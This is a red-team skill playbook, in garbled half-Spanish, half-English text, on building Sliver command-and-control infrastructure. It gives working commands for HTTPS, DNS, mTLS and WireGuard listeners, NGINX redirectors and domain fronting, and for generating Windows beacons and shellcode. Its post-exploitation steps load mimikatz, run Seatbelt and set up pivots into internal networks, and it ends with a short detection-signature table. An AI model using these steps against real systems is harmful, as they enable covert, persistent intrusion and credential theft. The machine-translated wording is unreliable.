---
name: building-c2-infrastructure-with-sliver-framework
description: Despliega y harden a Sliver C2 team servidor (BishopFox's Go-based adversary emulation framework) con multi-protocol listeners (mTLS, HTTP/S, DNS, WireGuard), redirectors, domain fronting, y multi-operator admitir para authorized red-team operations. Usa cuando standing up resistente C2 para a red-team engagement o generating beacon/session implantees que debe survive blue-team detección.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- c2-framework
- sliver
- comando-and-control
- adversary-simulation
- infraestructura
- post-exploitation
d3fend_techniques:
- archivo Metadata Consistency Validation
- certificado análisis
- Application Protocol comando análisis
- Content Format Conversion
- archivo Content análisis
nist_csf:
- ID.RA-01
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1071.001
- T1071.004
- T1573.002
- T1090.002
- T1105
- T1572
---
# Construcción de infraestructura de C2 con Sliver Framework

## Descripción general

Sliver es un framework de emulación adversarial de código abierto, multiplataforma desarrollado por BishopFox, escrito en Go. Proporciona a los equipos rojos con generación de implantes, canales C2 multi-protocolo (mTLS, HTTP/S, DNS, WireGuard), admisión multi-operador y capacidades extensas de post-exploitación. Sliver admite modos beacon (asincrónicos) y session (interactivos), lo que lo hace adecuado tanto para operaciones a largo plazo como para explotación interactiva. Una infraestructura Sliver correctamente arquitecturada utiliza redirectores, domain fronting y certificados HTTPS para mantener la resiliencia operativa y evitar la detección.

## Cuándo usarlo

- cuando desplegando o configurando capacidades del framework Sliver en tu entorno
- cuando estableciendo controles de seguridad alineados con requisitos de cumplimiento
- cuando construyendo o mejorando la arquitectura de seguridad para este dominio
- cuando realizando evaluaciones de seguridad que requieren esta implementación

## Requisitos previos

- Familiaridad con conceptos y herramientas de red teaming
- acceso a un entorno de prueba o laboratorio para ejecución segura
- Python 3.8+ con dependencias necesarias instaladas
- adecuada autorización para cualquier actividad de pruebas

## Objetivos

- Desplegar el servidor Sliver team en una infraestructura nube endurecida
- Configurar listeners HTTPS, mTLS, DNS y WireGuard
- Generar implantes (beacons y sessions) para plataformas objetivas
- Configurar redirectores NGINX o Apache entre implantes y el servidor team
- Implementar domain fronting mediante nubeflare o CDN-based
- Configurar acceso multi-operador con autenticación basada en certificados
- Establecer controles de seguridad operativos para comunicaciones C2

## mapeareo de MITRE ATT&CK

- **T1071.001** - Protocolos Web: Capa de aplicación
- **T1071.004** - Protocolos DNS: Capa de aplicación
- **T1573.002** - Canal cifrado: Criptografía asimétrica
- **T1090.002** - Proxy externo (Redirectors)
- **T1105** - Transferencia de herramientas de ingrediente
- **T1132.001** - Codificación de datos: Codificación estándar
- **T1572** - Tunneling de protocolos

## flujo de trabajo

### Fase 1: Despliegue del servidor team
1. Provisiona un VPS (e.g., DigitalOcean, Linode, AWS EC2) para el servidor team
2. Endurece el sistema operativo: desactiva autenticación por contraseña SSH, configura UFW/iptables, instala fail2ban
3. Instala Sliver usando el script oficial de instalación:
   ```bash
   curl https://sliver.sh/install | sudo bash
   ```
4. Inicia el demonio del servidor Sliver:
   ```bash
   systemctl start sliver
   # Or run interactively
   sliver-server
   ```
5. Genera archivos de configuración para operadores del equipo:
   ```bash
   new-operator --name operator1 --lhost <team-server-ip>
   ```

### Fase 2: Configuración de listeners
1. Configura un listener HTTPS con un certificado SSL legítimo:
   ```bash
   https --lhost 0.0.0.0 --lport 443 --domain c2.example.com --cert /path/to/cert.pem --key /path/to/key.pem
   ```
2. Configura un listener DNS como canal de fallback C2:
   ```bash
   dns --domains c2dns.example.com --lport 53
   ```
3. Configura un listener mTLS para sesiones de alto nivel de seguridad:
   ```bash
   mtls --lhost 0.0.0.0 --lport 8888
   ```
4. Configura un listener WireGuard para acceso tunneled:
   ```bash
   wg --lport 51820
   ```

### Fase 3: Configuración del redirector
1. Despliega un VPS separado como redirector (ubicado entre objetivos y servidor team)
2. Instala y configura NGINX como proxy inverso:
   ```nginx
   server {
       listen 443 ssl;
       server_name c2.example.com;
       ssl_certificate /etc/letsencrypt/live/c2.example.com/fullchain.pem;
       ssl_certificate_key /etc/letsencrypt/live/c2.example.com/privkey.pem;

       location / {
           proxy_pass https://<team-server-ip>:443;
           proxy_ssl_verify off;
           proxy_set_header Host $host;
           proxy_set_header X-Real-IP $remote_addr;
       }
   }
   ```
3. Configura reglas iptables en el servidor team para aceptar solo conexiones desde el redirector:
   ```bash
   iptables -A INPUT -p tcp --dport 443 -s <redirector-ip> -j ACCEPT
   iptables -A INPUT -p tcp --dport 443 -j DROP
   ```
4. Opcionalmente, configura nubeflare como capa CDN frente al redirector para domain fronting

### Fase 4: Generación de implantes
1. Genera un implante beacon HTTPS:
   ```bash
   generate beacon --http https://c2.example.com --os windows --arch amd64 --format exe --name payload
   ```
2. Genera un beacon DNS para redes restringidas:
   ```bash
   generate beacon --dns c2dns.example.com --os windows --arch amd64
   ```
3. Genera una carga útil shellcode para inyección:
   ```bash
   generate --http https://c2.example.com --os windows --arch amd64 --format shellcode
   ```
4. Configura intervalos de jitter y callbacks del beacon:
   ```bash
   generate beacon --http https://c2.example.com --seconds 60 --jitter 30
   ```

### Fase 5: Operaciones post-exploitación
1. Interactúa con beacons/sessions activas:
   ```bash
   beacons        # List active beacons
   use <beacon-id> # Interact with a beacon
   ```
2. Ejecuta módulos post-exploitación:
   ```bash
   ps              # Process listing
   netstat         # Network connections
   execute-assembly /path/to/Seatbelt.exe -group=all  # Run .NET assemblies
   sideload /path/to/mimikatz.dll  # Load DLLs
   ```
3. Configura pivots para acceso a la red interna:
   ```bash
   pivots tcp --bind 0.0.0.0:9898  # Create pivot listener on compromised host
   ```
4. Usa BOF (archivos de objetos Beacon) para ejecución en memoria:
   ```bash
   armory install sa-ldapsearch  # Install from armory
   sa-ldapsearch -- "(objectClass=user)"  # Execute BOF
   ```

## Herramientas y recursos

| herramienta | propósito | plataforma |
|------|---------|----------|
| Sliver servidor | Gestión del servidor C2 team y implantes | Linux/macOS/Windows |
| Sliver cliente | Consola de operador para miembros del equipo | multiplataforma |
| NGINX | Redirector y proxy inverso | Linux |
| Certbot | Generación de certificados SSL Let's Encrypt | Linux |
| nubeflare | CDN y domain fronting | nube |
| Armory | Gestión de paquetes BOF/extensiones Sliver | integrado |

## Firmas de detección

| Indicador | Método de detección |
|-----------|-----------------|
| Encabezados HTTP predeterminados de Sliver | Análisis del tráfico red para cadenas de usuario-Agent inusuales |
| mTLS en puertos no estándar | Registros de firewall para conexiones salientes a puertos inusuales |
| Consultas DNS TXT con alto entropía | Análisis de registros DNS para tráfico C2 codificado |
| Tráfico UDP WireGuard en puerto 51820 | Análisis del flujo red para patrones de handshake WireGuard |
| Hashes de archivos implante Sliver | Coincidencia de firmas EDR/AV contra muestras conocidas de Sliver |

## Criterios de validación

- [ ] Servidor team desplegado y endurecido con reglas de firewall
- [ ] Listener HTTPS configurado con certificado SSL válido
- [ ] Listener DNS configurado como canal de fallback C2
- [ ] Al menos un redirector desplegado entre objetivos y servidor team
- [ ] Acceso multi-operador configurado con certificados únicos
- [ ] Implantes generados para sistemas operativos objetivo
- [ ] Intervalos de callback y jitter del beacon configurados para stealth
- [ ] Módulos post-exploitación probados (listado de procesos, ejecución de ensamblaje .NET)
- [ ] Funcionalidad de pivots validada para acceso a la red interna
- [ ] Todo el tráfico C2 cifrado y pasando mediante redirectores